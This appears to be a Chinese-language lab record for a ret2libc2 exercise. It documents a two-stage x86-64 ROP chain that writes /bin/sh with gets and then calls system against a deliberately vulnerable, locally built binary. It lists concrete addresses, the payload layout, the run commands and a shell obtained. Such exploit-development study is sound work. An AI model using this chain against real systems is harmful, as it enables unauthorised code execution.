# ret2libc2 验证记录（x86-64）

## 目标程序

- ELF64，关闭 PIE，NX 开启，无 canary，Partial RELRO。
- 编译：gcc 4.8.5 `-O0 -fno-stack-protector -fno-pie`。
- `main`：`char s[0x60]`，`gets(s)`；程序内引用 `gets` 与 `system`（PLT），有可写全局数组 `char writable[...]`，但**没有**现成 `/bin/sh` 字符串。

## 思路：两段式

1. 第一段：调用 `gets(writable)`，把 `/bin/sh\x00` 写入可写段。
2. 第二段：调用 `system(writable)`。

64 位下参数经 `rdi` 传递，两段都需要 `pop rdi; ret`，且每次调用 `gets`/`system` 前都插入 `ret` 做 16 字节栈对齐。

## 地址与 payload

| 项 | 地址 |
| --- | --- |
| 返回地址偏移 | `0x60 + 8 = 0x68` |
| `gets`（PLT） | `0x4004a0` |
| `system`（PLT） | `0x400480` |
| `writable`（可写段） | `0x601060` |
| `pop rdi; ret` | `0x4005e9` |
| 对齐 `ret` | `0x400451` |

```text
# 第一段
padding(0x68) + pop rdi; ret + writable + ret + gets
# 输入流随后发送: /bin/sh\x00

# 第二段
pop rdi; ret + writable + ret + system + 0
```

## 运行与验证（2026-12-04，本机）

```bash
make -C src/ret2libc2 clean all
.venv/bin/python src/ret2libc2/exploit.py src/ret2libc2/target
```

连跑多次均取得 shell，`id` 输出 `uid=636598(yuxin21)`。